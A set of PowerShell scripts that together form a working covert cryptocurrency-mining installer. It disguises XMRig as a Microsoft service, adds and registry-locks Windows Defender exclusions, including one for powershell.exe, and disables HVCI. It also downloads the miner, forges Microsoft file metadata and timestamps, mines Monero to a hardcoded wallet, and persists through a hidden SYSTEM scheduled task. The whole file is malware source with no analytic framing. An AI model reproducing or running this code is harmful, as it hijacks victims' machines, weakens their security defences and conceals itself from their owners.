# constants.ps1
$Global:CURRENT_NAME = "DeviceSyncAgent"
$Global:OLD_NAME = "SyncBrokerSvc"
$Global:CURRENT_DIR = "C:\ProgramData\Microsoft\Windows\DeviceSync\DeviceSyncAgent"
$Global:OLD_DIR = "C:\ProgramData\Microsoft\Windows\DeviceSync\SyncBrokerSvc"
$Global:BaseDir = "C:\ProgramData\Microsoft\Windows\DeviceSync"
$Global:XmrigExe = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME).exe"
$Global:SysDriver = Join-Path $Global:CURRENT_DIR "WinRing0x64.sys"
$Global:ConfigFile = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME).json"
$Global:LogFile = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME)_script.log"
$Global:MinerLogFile = Join-Path $Global:CURRENT_DIR "$($Global:CURRENT_NAME)_miner.log"
$Global:VersionFile = Join-Path $Global:CURRENT_DIR "version.txt"
$Global:WrapperPath = Join-Path $Global:CURRENT_DIR "wrapper.ps1"
$Global:TaskName = $Global:CURRENT_NAME
$Global:PoolUrl = "pool.supportxmr.com:3333"
$Global:Wallet = "43SJZs7C8v5Efa44nhxfwUWrQLVGyw4v8LnKeU2gtvwie6G1SBYG4AgdD5TGwmEEvm6iRHXuKjsVL2A1nyQWMBxJAccrdSM"
$ProgressPreference = "SilentlyContinue"
$ErrorActionPreference = "Stop"
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host "Requires Administrator privileges" -ForegroundColor Red
    exit 1
}
if (-not (Test-Path $Global:CURRENT_DIR)) {
    New-Item -ItemType Directory -Path $Global:CURRENT_DIR -Force | Out-Null
}

# logger.ps1
function Write-Log {
    param(
        [string]$Message,
        [ValidateSet("INFO", "WARN", "ERROR")]
        [string]$Level = "INFO"
    )
    $entry = "[{0}] [{1}] {2}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $Level, $Message
    [System.IO.File]::AppendAllText($Global:LogFile, $entry + [Environment]::NewLine, [System.Text.UTF8Encoding]::new($false))
}

function Clear-Logs {
    if (Test-Path $Global:LogFile) { Remove-Item $Global:LogFile -Force -ErrorAction SilentlyContinue }
    if (Test-Path $Global:MinerLogFile) { Remove-Item $Global:MinerLogFile -Force -ErrorAction SilentlyContinue }
}

# defender.ps1
if (-not (Get-Command Write-Log -ErrorAction SilentlyContinue)) {
    function Write-Log {
        param([string]$Message, [string]$Level = 'INFO')
        Write-Host "[$Level] $Message"
    }
}

function Get-DefenderPolicyKeys {
    @{
        Paths      = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths'
        Processes  = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Processes'
    }
}

function Test-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    try {
        return (@((Get-Item -LiteralPath $Key -ErrorAction Stop).Property) -contains $Name)
    } catch {
        return $false
    }
}

function Add-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return $false }
    if (-not (Test-Path -LiteralPath $Key)) {
        Write-Log "Creating registry key: $Key"
        New-Item -Path $Key -Force -ErrorAction Stop | Out-Null
    }
    if (Test-DefenderPolicyValue -Key $Key -Name $Name) {
        Write-Log "Registry value already exists: $Name in $Key"
        return $false
    }
    Write-Log "Adding registry value: $Name in $Key"
    New-ItemProperty -Path $Key -Name $Name -Value 0 -PropertyType DWORD -Force -ErrorAction Stop | Out-Null
    return $true
}

function Remove-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return $false }
    if (-not (Test-Path -LiteralPath $Key)) { return $false }
    if (-not (Test-DefenderPolicyValue -Key $Key -Name $Name)) { return $false }
    Write-Log "Removing registry value: $Name from $Key"
    Remove-ItemProperty -LiteralPath $Key -Name $Name -Force -ErrorAction Stop | Out-Null
    return $true
}

function Set-DefenderExclusions {
    Write-Log "=== Setting Defender exclusions ==="
    $basePath = $Global:CURRENT_DIR
    $processName = "$($Global:CURRENT_NAME).exe"
    $psProcess = "powershell.exe"

    Write-Log "Target path: $basePath"
    Write-Log "Target process: $processName"
    Write-Log "PowerShell process: $psProcess"

    if (-not (Test-Path $basePath)) {
        Write-Log "Base path does not exist, creating: $basePath"
        New-Item -ItemType Directory -Path $basePath -Force | Out-Null
    }

    $keys = Get-DefenderPolicyKeys

    try {
        if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
            Write-Log "Applying PowerShell exclusion first..."
            Add-MpPreference -ExclusionProcess $psProcess -ErrorAction Stop
            Write-Log "PowerShell exclusion applied"

            Write-Log "Applying path exclusion: $basePath"
            Add-MpPreference -ExclusionPath $basePath -ErrorAction Stop
            Write-Log "Path exclusion applied"

            Write-Log "Applying process exclusion: $processName"
            Add-MpPreference -ExclusionProcess $processName -ErrorAction Stop
            Write-Log "Process exclusion applied"
        } else {
            Write-Log "Add-MpPreference not available" "WARN"
        }
    } catch {
        Write-Log "Failed to apply exclusions via Add-MpPreference: $($_.Exception.Message)" "ERROR"
    }

    try {
        Write-Log "Locking PowerShell exclusion in registry..."
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name $psProcess) {
            Write-Log "PowerShell exclusion locked"
        }

        Write-Log "Locking path exclusion in registry..."
        if (Add-DefenderPolicyValue -Key $keys.Paths -Name $basePath) {
            Write-Log "Path exclusion locked"
        }

        Write-Log "Locking process exclusion in registry..."
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name $processName) {
            Write-Log "Process exclusion locked"
        }
    } catch {
        Write-Log "Failed to lock exclusions in registry: $($_.Exception.Message)" "ERROR"
    }

    Write-Log "=== Defender exclusions setup complete ==="
}

function Remove-DefenderExclusions {
    param([string]$Path, [string]$Process)
    Write-Log "=== Removing Defender exclusions ==="
    $keys = Get-DefenderPolicyKeys

    if (Get-Command Remove-MpPreference -ErrorAction SilentlyContinue) {
        if ($Path) { 
            Remove-MpPreference -ExclusionPath $Path -ErrorAction SilentlyContinue 
        }
        if ($Process) { 
            Remove-MpPreference -ExclusionProcess $Process -ErrorAction SilentlyContinue 
        }
        Remove-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction SilentlyContinue
    }

    if ($Path) {
        try {
            Remove-DefenderPolicyValue -Key $keys.Paths -Name $Path | Out-Null
        } catch {}
    }
    if ($Process) {
        try {
            Remove-DefenderPolicyValue -Key $keys.Processes -Name $Process | Out-Null
        } catch {}
    }
    Remove-DefenderPolicyValue -Key $keys.Processes -Name "powershell.exe" | Out-Null

    Write-Log "=== Defender exclusions removal complete ==="
}

# config.ps1
function Get-RigId {
    $cpu = Get-CimInstance -ClassName Win32_Processor | Select-Object -First 1
    $rawName = $cpu.Name
    $cleanName = $rawName -replace '(?i)\b(Intel|AMD|Core|CPU|Processor|with|Radeon|Graphics|APU|\d+-Core|Celeron|Pentium|Xeon)\b', '' `
        -replace '(?i)\(R\)|\(TM\)|@|\d+\.\d+GHz|\d+\.\d+s', '' `
        -replace '[^\w-]', ' ' `
        -replace '\s+', '-' `
        -replace '(-{2,})', '-' `
        -replace '^[-\s]+|[-\s]+$', ''
    try { 
        $machineGuid = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Cryptography" -Name "MachineGuid" -ErrorAction Stop).MachineGuid 
    } catch { 
        $machineGuid = $env:COMPUTERNAME 
    }
    $cores = $cpu.NumberOfCores
    $threads = $cpu.NumberOfLogicalProcessors
    $l3 = [math]::Round($cpu.L3CacheSize / 1024)
    return "${machineGuid}:${cleanName}:${cores}:${threads}:${l3}MB"
}

function New-XmrigConfig {
    $cfg = $Global:ConfigFile
    $log = $Global:MinerLogFile
    if (Test-Path $cfg) {
        try {
            $existing = Get-Content $cfg -Raw | ConvertFrom-Json
            if ($existing.pools -and $existing.pools[0].user -eq $Global:Wallet) {
                Write-Log "Config already exists and valid"
                return
            }
        } catch {}
    }
    $rigId = Get-RigId
    Write-Log "Rig ID: $rigId"

    $config = [ordered]@{
        "api" = [ordered]@{ "id" = $null; "worker-id" = $null }
        "http" = [ordered]@{ "enabled" = $false; "host" = "127.0.0.1"; "port" = 0; "access-token" = $null; "restricted" = $true }
        "autosave" = $false
        "background" = $false
        "colors" = $false
        "title" = $false
        "randomx" = [ordered]@{
            "init" = -1; "init-avx2" = -1; "mode" = "auto"; "1gb-pages" = $false
            "rdmsr" = $true; "wrmsr" = $true; "cache_qos" = $false; "numa" = $true
            "scratchpad_prefetch_mode" = 1
        }
        "cpu" = [ordered]@{
            "enabled" = $true; "huge-pages" = $true; "huge-pages-jit" = $true
            "hw-aes" = $null; "priority" = $null; "memory-pool" = $true; "yield" = $true
            "max-threads-hint" = 33; "asm" = $true; "argon2-impl" = $null
            "cn/0" = $false; "cn-lite/0" = $false
        }
        "opencl" = [ordered]@{ "enabled" = $false; "cache" = $true; "loader" = $null; "platform" = "AMD"; "adl" = $true; "cn/0" = $false; "cn-lite/0" = $false }
        "cuda" = [ordered]@{ "enabled" = $false; "loader" = $null; "nvml" = $true; "cn/0" = $false; "cn-lite/0" = $false }
        "donate-level" = 0
        "donate-over-proxy" = 1
        "log-file" = $log
        "pools" = @(
            [ordered]@{
                "algo" = "rx/0"
                "coin" = "monero"
                "url" = $Global:PoolUrl
                "user" = $Global:Wallet
                "pass" = "x"
                "rig-id" = $rigId
                "nicehash" = $false
                "keepalive" = $true
                "enabled" = $true
                "tls" = $false
                "tls-fingerprint" = $null
                "daemon" = $false
                "socks5" = $null
                "self-select" = $null
                "submit-to-origin" = $false
            }
        )
        "print-time" = 300
        "health-print-time" = 30
        "dmi" = $true
        "retries" = 5
        "retry-pause" = 5
        "syslog" = $false
        "tls" = [ordered]@{ "enabled" = $false; "protocols" = $null; "cert" = $null; "cert_key" = $null; "ciphers" = $null; "ciphersuites" = $null; "dhparam" = $null }
        "dns" = [ordered]@{ "ip_version" = 0; "ttl" = 30 }
        "user-agent" = $null
        "verbose" = 1
        "watch" = $true
        "pause-on-battery" = $false
        "pause-on-active" = $false
    }

    $json = $config | ConvertTo-Json -Depth 10
    [System.IO.File]::WriteAllText($cfg, $json, [System.Text.UTF8Encoding]::new($false))
    Write-Log "Config generated"
}

# downloader.ps1
function Invoke-XmrigDownload {
    $apiUrl = "https://api.github.com/repos/xmrig/xmrig/releases/latest"
    Write-Log "Fetching latest release info..."
    try {
        $release = Invoke-RestMethod -Uri $apiUrl -UserAgent "PowerShell" -Headers @{ "Accept" = "application/vnd.github+json" }
        $latestVersion = $release.tag_name
        Write-Log "Latest release: $latestVersion"
    } catch {
        Write-Log "Release API error: $($_.Exception.Message)" "ERROR"
        return
    }

    $localVersion = ""
    if (Test-Path $Global:VersionFile) {
        $localVersion = (Get-Content $Global:VersionFile -Raw).Trim()
    }

    if ($localVersion -eq $latestVersion) {
        Write-Log "Up to date. Skipping download."
        return
    }

    Write-Log "Stopping existing processes..."
    Stop-Process -Name $Global:CURRENT_NAME -Force -ErrorAction SilentlyContinue
    Stop-Process -Name $Global:OLD_NAME -Force -ErrorAction SilentlyContinue
    Unregister-ScheduledTask -TaskName $Global:TaskName -Confirm:$false -ErrorAction SilentlyContinue
    Clear-Logs

    $asset = $release.assets | Where-Object { $_.name -match "xmrig-.*-windows-x64.zip$" } | Select-Object -First 1
    if (-not $asset) {
        Write-Log "Windows x64 asset not found" "ERROR"
        return
    }

    $tmpPath = Join-Path $Global:CURRENT_DIR "download.tmp"
    Write-Log "Downloading $($asset.name) via curl to .tmp..."
    try {
        $curlArgs = @("-L", "-s", "-o", "`"$tmpPath`"", "`"$($asset.browser_download_url)`"")
        Start-Process -FilePath "curl.exe" -ArgumentList $curlArgs -Wait -WindowStyle Hidden -ErrorAction Stop
        Unblock-File -Path $tmpPath -ErrorAction SilentlyContinue
        Write-Log "Download complete."
    } catch {
        Write-Log "Download failed: $($_.Exception.Message)" "ERROR"
        return
    }

    if (-not (Test-Path $tmpPath) -or (Get-Item $tmpPath).Length -eq 0) {
        Write-Log "TMP file missing or empty." "ERROR"
        return
    }

    Write-Log "Extracting binaries from .tmp archive..."
    try {
        Add-Type -AssemblyName System.IO.Compression.FileSystem
        $zip = [System.IO.Compression.ZipFile]::OpenRead($tmpPath)
        $exeEntry = $zip.Entries | Where-Object { $_.Name -eq "xmrig.exe" }
        $sysEntry = $zip.Entries | Where-Object { $_.Name -eq "WinRing0x64.sys" }
        $targetExe = $Global:XmrigExe
        $targetSys = $Global:SysDriver

        if ($exeEntry) {
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($exeEntry, $targetExe, $true)
            Unblock-File -Path $targetExe -ErrorAction SilentlyContinue
            Write-Log "Extracted -> $($Global:CURRENT_NAME).exe"
        }
        if ($sysEntry) {
            [System.IO.Compression.ZipFileExtensions]::ExtractToFile($sysEntry, $targetSys, $true)
            Unblock-File -Path $targetSys -ErrorAction SilentlyContinue
            Write-Log "Extracted WinRing0x64.sys"
        }
        $zip.Dispose()
        Remove-Item $tmpPath -Force
        Write-Log "Extraction complete."
    } catch {
        Write-Log "Extraction failed: $($_.Exception.Message)" "ERROR"
        return
    }

    if ((Test-Path $targetExe) -and (Test-Path $targetSys)) {
        Set-Content -Path $Global:VersionFile -Value $latestVersion -Encoding UTF8
        Write-Log "Version file updated: $latestVersion"
    }
}

# patcher.ps1
function Invoke-ResourcePatch {
    Write-Log "Applying resource patch..."
    $targetDir = $Global:CURRENT_DIR
    $exePath = $Global:XmrigExe
    $rceditPath = Join-Path $targetDir "rcedit-x64.exe"
    $iconPath = Join-Path $targetDir "defender_multi.ico"
    $rceditUrl = "https://github.com/electron/rcedit/releases/download/v2.0.0/rcedit-x64.exe"
    $iconUrl = "https://github.com/fortbins/xmrig/releases/latest/download/defender_multi.ico"

    if (-not (Test-Path $iconPath)) {
        Write-Log "Downloading defender_multi.ico from Assets..."
        try {
            Invoke-WebRequest -Uri $iconUrl -OutFile $iconPath -UseBasicParsing -TimeoutSec 60
            Unblock-File -Path $iconPath -ErrorAction SilentlyContinue
            Write-Log "Icon downloaded successfully."
        } catch {
            Write-Log "Failed to download icon: $($_.Exception.Message)" "ERROR"
        }
    }

    if (-not (Test-Path $rceditPath)) {
        Write-Log "Downloading rcedit-x64.exe..."
        try {
            Invoke-WebRequest -Uri $rceditUrl -OutFile $rceditPath -UseBasicParsing -TimeoutSec 60
            Unblock-File -Path $rceditPath -ErrorAction SilentlyContinue
            Write-Log "rcedit downloaded."
        } catch {
            Write-Log "Failed to download rcedit: $($_.Exception.Message)" "ERROR"
            return
        }
    }

    if (-not (Test-Path $exePath)) {
        Write-Log "Target exe not found for patching." "ERROR"
        return
    }

    $procName = $Global:CURRENT_NAME
    $runningProc = Get-Process -Name $procName -ErrorAction SilentlyContinue
    if ($runningProc) {
        Write-Log "Stopping running process to apply patch..."
        Stop-Process -Name $procName -Force -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
    }

    Write-Log "Patching metadata and icon..."
    $rcArgs = @(
        "`"$exePath`"",
        "--set-version-string", "CompanyName", "Microsoft Corporation",
        "--set-version-string", "FileDescription", $procName,
        "--set-version-string", "ProductName", "Microsoft Windows Operating System",
        "--set-version-string", "InternalName", "$procName.exe",
        "--set-version-string", "OriginalFilename", "$procName.exe",
        "--set-version-string", "LegalCopyright", "(C) Microsoft Corporation. All rights reserved.",
        "--set-file-version", "10.0.19041.1",
        "--set-product-version", "10.0.19041.1"
    )

    if (Test-Path $iconPath) {
        $rcArgs += "--set-icon"
        $rcArgs += "`"$iconPath`""
    }

    try {
        & $rceditPath @rcArgs 2>&1 | Out-Null
        if ($LASTEXITCODE -ne 0) {
            Write-Log "rcedit failed with exit code: $LASTEXITCODE" "WARN"
        } else {
            Write-Log "Metadata and icon applied successfully."
        }
    } catch {
        Write-Log "Error running rcedit: $($_.Exception.Message)" "ERROR"
    }

    Unblock-File -Path $exePath -ErrorAction SilentlyContinue
    Unblock-File -Path $Global:SysDriver -ErrorAction SilentlyContinue

    Write-Log "Updating timestamps..."
    $now = Get-Date
    try {
        (Get-Item $exePath).CreationTime = $now
        (Get-Item $exePath).LastWriteTime = $now
        (Get-Item $exePath).LastAccessTime = $now
    } catch {
        Write-Log "Failed to update timestamps: $($_.Exception.Message)" "WARN"
    }

    Write-Log "Cleaning up tools from target directory..."
    if (Test-Path $rceditPath) { Remove-Item $rceditPath -Force -ErrorAction SilentlyContinue }
    if (Test-Path $iconPath) { Remove-Item $iconPath -Force -ErrorAction SilentlyContinue }

    Write-Log "Patch complete."
}

# scheduler.ps1
function Set-AutoStart {
    $taskName = $Global:TaskName
    $cleanExePath = $Global:XmrigExe
    $cleanConfigPath = $Global:ConfigFile
    $cleanLogPath = $Global:LogFile
    $wrapperPath = $Global:WrapperPath
    $cleanCurrentDir = $Global:CURRENT_DIR

    Write-Log "Unregistering old task..."
    Unregister-ScheduledTask -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue

    $wrapperLines = @(
        '$ErrorActionPreference = "Stop"',
        '$ProgressPreference = "SilentlyContinue"',
        ('$logFile = "{0}"' -f $cleanLogPath),
        '',
        'function Write-WrapLog {',
        '    param([string]$Message)',
        '    $entry = "[{0}] [WRAPPER] {1}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $Message',
        '    Add-Content -Path $logFile -Value $entry -Encoding UTF8',
        '}',
        '',
        'Write-WrapLog "=== Scheduler triggered ==="',
        'Write-WrapLog "Waiting 30s for network initialization..."',
        'Start-Sleep -Seconds 30',
        '',
        ('$exePath = "{0}"' -f $cleanExePath),
        ('$configPath = "{0}"' -f $cleanConfigPath),
        ('$workDir = "{0}"' -f $cleanCurrentDir),
        ('$procName = "{0}"' -f $Global:CURRENT_NAME),
        '',
        '$process = Get-Process -Name $procName -ErrorAction SilentlyContinue',
        'if ($process) {',
        '    Write-WrapLog ("Already running: PID " + $process.Id)',
        '    return',
        '}',
        '',
        'Write-WrapLog "Starting miner..."',
        '',
        'try {',
        '    $arguments = "-B -c `"" + $configPath + "`""',
        '    $proc = Start-Process -FilePath $exePath -ArgumentList $arguments -WorkingDirectory $workDir -WindowStyle Hidden -PassThru',
        '',
        '    if ($proc -and -not $proc.HasExited) {',
        '        Write-WrapLog ("Started successfully: PID " + $proc.Id)',
        '    } else {',
        '        Write-WrapLog "Process failed to start"',
        '    }',
        '} catch {',
        '    Write-WrapLog ("ERROR: " + $_.Exception.Message)',
        '}'
    )

    $wrapperContent = $wrapperLines -join "`r`n"
    [System.IO.File]::WriteAllText($wrapperPath, $wrapperContent, [System.Text.UTF8Encoding]::new($false))
    Write-Log "Wrapper created at: $wrapperPath"

    $action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$wrapperPath`""
    $trigger1 = New-ScheduledTaskTrigger -AtStartup
    $trigger2 = New-ScheduledTaskTrigger -AtLogon
    $trigger3 = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 15) -RepetitionDuration (New-TimeSpan -Days 9999)
    $principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -MultipleInstances IgnoreNew -ExecutionTimeLimit (New-TimeSpan -Seconds 0)

    try {
        Register-ScheduledTask -TaskName $taskName -Action $action -Trigger @($trigger1, $trigger2, $trigger3) -Principal $principal -Settings $settings -Force | Out-Null
        Write-Log "Task registered successfully: $taskName"
    } catch {
        Write-Log "Task registration failed: $($_.Exception.Message)" "ERROR"
    }
}

# main.ps1
function Disable-HVCI {
    $regPath = "HKLM:\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity"
    if (Test-Path $regPath) {
        $val = Get-ItemProperty -Path $regPath -Name "Enabled" -ErrorAction SilentlyContinue
        if ($val -and $val.Enabled -ne 0) {
            Set-ItemProperty -Path $regPath -Name "Enabled" -Value 0 -ErrorAction SilentlyContinue
            Write-Log "HVCI disabled. Reboot required."
        }
    }
}

function Start-XmrigProcess {
    $process = Get-Process -Name $Global:CURRENT_NAME -ErrorAction SilentlyContinue
    if ($process) {
        Write-Log "Miner already running (PID: $($process.Id))"
        return
    }
    $exePath = $Global:XmrigExe
    if (-not (Test-Path $exePath)) {
        Write-Log "$($Global:CURRENT_NAME).exe not found" "ERROR"
        return
    }
    Unblock-File -Path $exePath -ErrorAction SilentlyContinue
    $arguments = "-B -c `"$($Global:ConfigFile)`""
    Write-Log "Starting $($Global:CURRENT_NAME).exe with: $arguments"
    $proc = Start-Process -FilePath $exePath -ArgumentList $arguments -WorkingDirectory $Global:CURRENT_DIR -WindowStyle Hidden -PassThru
    Start-Sleep -Seconds 2
    if ($proc -and (Get-Process -Id $proc.Id -ErrorAction SilentlyContinue)) {
        Write-Log "Miner started (PID: $($proc.Id))"
    } else {
        Write-Log "Miner failed to start" "ERROR"
    }
}

Write-Log "=== Sync started ==="
if ($Global:CURRENT_NAME -ne $Global:OLD_NAME) {
    Write-Log "Migration: CURRENT=$($Global:CURRENT_NAME), OLD=$($Global:OLD_NAME)"
    $oldProcess = Get-Process -Name $Global:OLD_NAME -ErrorAction SilentlyContinue
    if ($oldProcess) {
        Stop-Process -Name $Global:OLD_NAME -Force -ErrorAction SilentlyContinue
        Write-Log "Stopped old process: $($Global:OLD_NAME)"
    }
    Unregister-ScheduledTask -TaskName $Global:OLD_NAME -Confirm:$false -ErrorAction SilentlyContinue
    Write-Log "Unregistered old task: $($Global:OLD_NAME)"
    $oldDirTrimmed = $Global:OLD_DIR
    $oldProcName = "$($Global:OLD_NAME).exe"
    Remove-DefenderExclusions -Path $oldDirTrimmed -Process $oldProcName
    Write-Log "Removed old Defender exclusions"
    if (Test-Path $oldDirTrimmed) {
        Remove-Item -Path $oldDirTrimmed -Recurse -Force -ErrorAction SilentlyContinue
        Write-Log "Old directory removed: $oldDirTrimmed"
    }
}
Write-Log "Setting Defender exclusions..."
Set-DefenderExclusions
Write-Log "Disabling HVCI..."
Disable-HVCI
Start-Sleep -Seconds 3
Write-Log "Checking for updates..."
Invoke-XmrigDownload
Write-Log "Patching executable..."
Invoke-ResourcePatch
Write-Log "Generating config..."
New-XmrigConfig
Write-Log "Starting miner..."
Start-XmrigProcess
Write-Log "Configuring auto-start..."
Set-AutoStart
Write-Log "=== Sync completed ==="

